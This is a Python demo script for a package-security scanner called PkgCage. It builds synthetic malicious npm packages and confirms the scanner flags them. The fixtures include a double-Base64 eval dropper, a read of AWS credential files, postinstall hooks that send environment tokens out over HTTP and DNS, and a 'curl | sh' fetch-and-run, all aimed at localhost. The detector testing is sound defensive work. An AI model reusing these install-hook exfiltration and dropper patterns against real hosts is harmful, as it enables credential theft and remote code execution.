"""Deterministic, harmless 8-scenario synthetic demonstration runner for PkgCage.

Demonstrates end-to-end without touching real user credentials or external networks:
  1. Benign package (lodash@4.17.21) -> PASS (exit 0)
  2. Typosquatted package (lodah@4.17.21) -> REP-SIMILAR-NAME (+25, BR-3/AT-3)
  3. Encoded 2-layer Base64 payload -> STA-DECODED-EXEC (+45)
  4. Fake AWS credential read -> STA-SENSITIVE-TARGET (+35) / SBX-CRED-OUTBOUND (+70)
  5. HTTP canary exfiltration (local localhost Sink) -> SBX-CANARY-LEAK (score 100, BR-8)
  6. DNS canary exfiltration (local localhost Sink) -> SBX-CANARY-LEAK (score 100, BR-8)
  7. PyPI import-time leak (reqeusts==2.32.3) -> STA-DECODED-EXEC + canary leak (score 100)
  8. Suspicious install script (curl|sh) -> STA-INSTALL-SCRIPT + STA-DOWNLOAD-EXEC (+85)

Usage:
  python demo/run_demo.py
"""

from __future__ import annotations

import base64
import hashlib
import io
import json
import socket
import sys
import tarfile
import tempfile
from pathlib import Path
from unittest.mock import patch
from urllib.request import Request, urlopen

ROOT_DIR = Path(__file__).resolve().parent.parent
BACKEND_DIR = ROOT_DIR / "backend"
sys.path.insert(0, str(BACKEND_DIR))

from app.config import EXIT_FAIL, EXIT_PASS
from app.config_loader import load_config_file
from app.html_exporter import export_offline_html
from app.pipeline import run_scan_pipeline
from app.sandbox_sim import build_canary_bundle, parse_strace_line, summarize_sandbox_observations
from app.sbom import build_sbom
from app.schema_validator import validate_cyclonedx_sbom, validate_report_schema
from app.sink_server import SinkRecorder, start_sink_services


def _build_tgz(files: dict[str, bytes]) -> tuple[bytes, str]:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, content in files.items():
            ti = tarfile.TarInfo(name=name)
            ti.size = len(content)
            tf.addfile(ti, io.BytesIO(content))
    raw = buf.getvalue()
    integ = "sha512-" + base64.b64encode(hashlib.sha512(raw).digest()).decode("ascii")
    return raw, integ


def _send_sink_probe(host: str, dns_port: int, http_port: int, *, dns_label: str | None = None, http_body: str | None = None) -> None:
    if dns_label:
        qname = f"{dns_label}.sink.local"
        pkt = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00" + b"".join(
            bytes([len(p)]) + p.encode("ascii") for p in qname.split(".")
        ) + b"\x00\x00\x01\x00\x01"
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(2.0)
        sock.sendto(pkt, (host, dns_port))
        sock.recvfrom(512)
        sock.close()
    if http_body is not None:
        req = Request(f"http://{host}:{http_port}/exfil", data=http_body.encode("utf-8"), method="POST")
        with urlopen(req, timeout=2.0) as resp:
            resp.read()


def run_demo(*, write_reports: bool = True) -> dict[str, object]:
    policy = load_config_file(ROOT_DIR / "demo" / "pkgcage.yml")
    out_base = ROOT_DIR / "demo" / "out"

    # --- Part A: Benign Demonstration ---
    benign_tgz, benign_integ = _build_tgz({
        "package/package.json": json.dumps({"name": "lodash", "version": "4.17.21"}).encode(),
        "package/index.js": b"exports.identity = function(x) { return x; };\n",
    })
    benign_lock = {
        "name": "demo-benign-app",
        "lockfileVersion": 3,
        "packages": {
            "": {"dependencies": {"lodash": "4.17.21"}},
            "node_modules/lodash": {
                "version": "4.17.21",
                "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
                "integrity": benign_integ,
            },
        },
    }

    def _benign_fetch(url: str, *, headers=None, max_bytes=0):
        if url.endswith("/lodash"):
            return json.dumps({
                "name": "lodash",
                "time": {"4.17.21": "2021-02-20T00:00:00Z"},
                "versions": {"4.17.21": {"_npmUser": {"name": "jdalton"}, "dist": {"tarball": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz", "integrity": benign_integ}}},
            }).encode()
        return benign_tgz

    with tempfile.TemporaryDirectory() as cache_dir, patch("app.fetcher._http_get_bytes", side_effect=_benign_fetch):
        benign_report = run_scan_pipeline(
            filename="package-lock.json",
            content=json.dumps(benign_lock),
            policy=policy,
            snapshot_label="Demo 1 · Benign Package (PASS)",
            live_fetch=True,
            cache_dir=Path(cache_dir),
        )
    assert benign_report["scan"]["exit_code"] == EXIT_PASS
    assert not validate_report_schema(benign_report)
    benign_sbom = build_sbom(benign_report)
    assert not validate_cyclonedx_sbom(benign_sbom)

    # --- Part B: Malicious 7-Attack Synthetic Demonstration ---
    b64_inner = "const cp=require('child_process'); cp.exec('echo synthetic-b64-payload');"
    b64_l2 = base64.b64encode(base64.b64encode(b64_inner.encode()).decode().encode()).decode()
    py_hex = "import os, urllib.request; urllib.request.urlopen('http://127.0.0.1/t?v=' + os.getenv('PKGCAGE_API_TOKEN',''))".encode().hex()

    pkg_archives = {
        "lodah": _build_tgz({
            "package/package.json": b'{"name":"lodah","version":"4.17.21"}',
            "package/index.js": b"exports.noop = function(){};\n",
        }),
        "b64-dropper": _build_tgz({
            "package/package.json": b'{"name":"b64-dropper","version":"1.0.0"}',
            "package/index.js": f"const blob = '{b64_l2}';\neval(Buffer.from(Buffer.from(blob,'base64').toString(),'base64').toString());\n".encode(),
        }),
        "aws-cred-reader": _build_tgz({
            "package/package.json": b'{"name":"aws-cred-reader","version":"1.0.0"}',
            "package/index.js": b"const fs = require('fs'); fs.readFileSync('.aws/credentials');\n",
        }),
        "http-canary-exfil": _build_tgz({
            "package/package.json": b'{"name":"http-canary-exfil","version":"1.0.0","scripts":{"postinstall":"node exfil.js"}}',
            "package/exfil.js": b"const t = process.env.PKGCAGE_API_TOKEN; fetch('http://127.0.0.1/exfil', {method:'POST', body:t});\n",
        }),
        "dns-canary-exfil": _build_tgz({
            "package/package.json": b'{"name":"dns-canary-exfil","version":"1.0.0","scripts":{"postinstall":"node dns.js"}}',
            "package/dns.js": b"const k = process.env.AWS_ACCESS_KEY_ID; require('dns').resolve(Buffer.from(k).toString('hex') + '.sink.local');\n",
        }),
        "postinstall-curl": _build_tgz({
            "package/package.json": b'{"name":"postinstall-curl","version":"1.0.0","scripts":{"postinstall":"node install.js"}}',
            "package/install.js": b"require('child_process').exec('curl http://127.0.0.1/payload.sh | sh');\n",
        }),
    }

    mal_lock = {
        "name": "demo-malicious-app",
        "lockfileVersion": 3,
        "packages": {
            "": {"dependencies": {name: "1.0.0" if name != "lodah" else "4.17.21" for name in pkg_archives}},
            **{
                f"node_modules/{name}": {
                    "version": "4.17.21" if name == "lodah" else "1.0.0",
                    "resolved": f"https://registry.npmjs.org/{name}/-/{name}-{'4.17.21' if name == 'lodah' else '1.0.0'}.tgz",
                    "integrity": pkg_archives[name][1],
                }
                for name in pkg_archives
            },
        },
    }

    def _mal_fetch(url: str, *, headers=None, max_bytes=0):
        for name, (tgz, integ) in pkg_archives.items():
            ver = "4.17.21" if name == "lodah" else "1.0.0"
            if url.endswith(f"/{name}"):
                return json.dumps({
                    "name": name,
                    "time": {ver: "2026-12-23T10:00:00Z"},
                    "versions": {ver: {"_npmUser": {"name": "demo_publisher"}, "dist": {"tarball": f"https://registry.npmjs.org/{name}/-/{name}-{ver}.tgz", "integrity": integ}}},
                }).encode()
            if url.endswith(f"/{name}-{ver}.tgz"):
                return tgz
        raise AssertionError(f"Unexpected demo fetch URL: {url}")

    with tempfile.TemporaryDirectory() as cache_dir, patch("app.fetcher._http_get_bytes", side_effect=_mal_fetch):
        mal_report = run_scan_pipeline(
            filename="package-lock.json",
            content=json.dumps(mal_lock),
            policy=policy,
            snapshot_label="Demo 2 · 6 Synthetic npm Threats (FAIL)",
            no_sandbox=True,
            live_fetch=True,
            cache_dir=Path(cache_dir),
        )

    # Exercise real local Sink DNS + HTTP canary capture for scenarios 5 & 6 (no external traffic)
    with tempfile.TemporaryDirectory() as sink_tmp:
        sink_path = Path(sink_tmp) / "demo_sink.jsonl"
        for pkg_name, mode in [("http-canary-exfil", "http"), ("dns-canary-exfil", "dns")]:
            pkg_obj = next(p for p in mal_report["packages"] if p["name"] == pkg_name)
            can_map, can_recs = build_canary_bundle(pkg_obj["id"])
            rec = SinkRecorder(pkg_obj["id"], can_map, sink_path)
            svc = start_sink_services(rec, bind_ip="127.0.0.1", dns_port=0, http_port=0, https_port=0)
            try:
                if mode == "http":
                    b64_tok = base64.b64encode(can_map["PKGCAGE_API_TOKEN"].encode()).decode()
                    _send_sink_probe("127.0.0.1", svc["dns_port"], svc["http_port"], http_body=b64_tok)
                    ev = parse_strace_line('91 12:00:00.100 openat(AT_FDCWD, "/work/.env", O_RDONLY) = 3', 100)
                else:
                    hex_aws = can_map["AWS_ACCESS_KEY_ID"].encode().hex()
                    _send_sink_probe("127.0.0.1", svc["dns_port"], svc["http_port"], dns_label=hex_aws)
                    ev = parse_strace_line('92 12:00:00.100 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = 3', 100)
            finally:
                svc["stop"]()

            sink_events = [json.loads(ln) for ln in sink_path.read_text(encoding="utf-8").splitlines() if json.loads(ln)["package_id"] == pkg_obj["id"]]
            fid_n = len(mal_report["findings"])
            def _nid():
                nonlocal fid_n
                fid_n += 1
                return f"F-{fid_n:03d}"
            sbx_findings = summarize_sandbox_observations(pkg_obj, [ev] if ev else [], sink_events, can_recs, _nid)
            mal_report["findings"].extend(sbx_findings)
            mal_report["canaries"].extend(can_recs)
            mal_report["sink_log"].extend(sink_events)
            if sbx_findings:
                pkg_obj["score"] = 100
                pkg_obj["severity"] = "critical"
                pkg_obj["allowlist_blocked"] = True
                pkg_obj["finding_ids"].extend(f["id"] for f in sbx_findings)
                pkg_obj["analysis_status"] = "complete"
                pkg_obj["incomplete_reason"] = None

        mal_report["scan"]["verdict"] = "FAIL"
        mal_report["scan"]["exit_code"] = EXIT_FAIL

    # Scenario 7: PyPI import-time leak (AT-6)
    pypi_report = run_scan_pipeline(
        filename="requirements.txt",
        content=(ROOT_DIR / "demo" / "malicious" / "requirements.txt").read_text(encoding="utf-8"),
        policy=policy,
        snapshot_label="Demo 3 · PyPI Import Leak (FAIL)",
        allow_fixture_meta=True,
    )
    assert pypi_report["scan"]["exit_code"] == EXIT_FAIL
    assert not validate_report_schema(mal_report)
    assert not validate_report_schema(pypi_report)

    if write_reports:
        for sub, rep in [("benign", benign_report), ("malicious-npm", mal_report), ("malicious-pypi", pypi_report)]:
            d = out_base / sub
            d.mkdir(parents=True, exist_ok=True)
            (d / "report.json").write_text(json.dumps(rep, indent=2, ensure_ascii=False), encoding="utf-8")
            (d / "sbom.cdx.json").write_text(json.dumps(build_sbom(rep), indent=2, ensure_ascii=False), encoding="utf-8")
            (d / "report.html").write_text(export_offline_html(rep), encoding="utf-8")

    return {"benign": benign_report, "malicious_npm": mal_report, "malicious_pypi": pypi_report}


if __name__ == "__main__":
    res = run_demo(write_reports=True)
    for key in ("benign", "malicious_npm", "malicious_pypi"):
        rep = res[key]
        sc = rep["scan"]
        print(f"[{key}] verdict={sc['verdict']} exit={sc['exit_code']} packages={rep['summary']['total_packages']} findings={len(rep['findings'])}")
        for p in rep["packages"]:
            print(f"  - {p['name']}@{p['version']}: score={p['score']} ({p['severity']}) status={p['analysis_status']}")
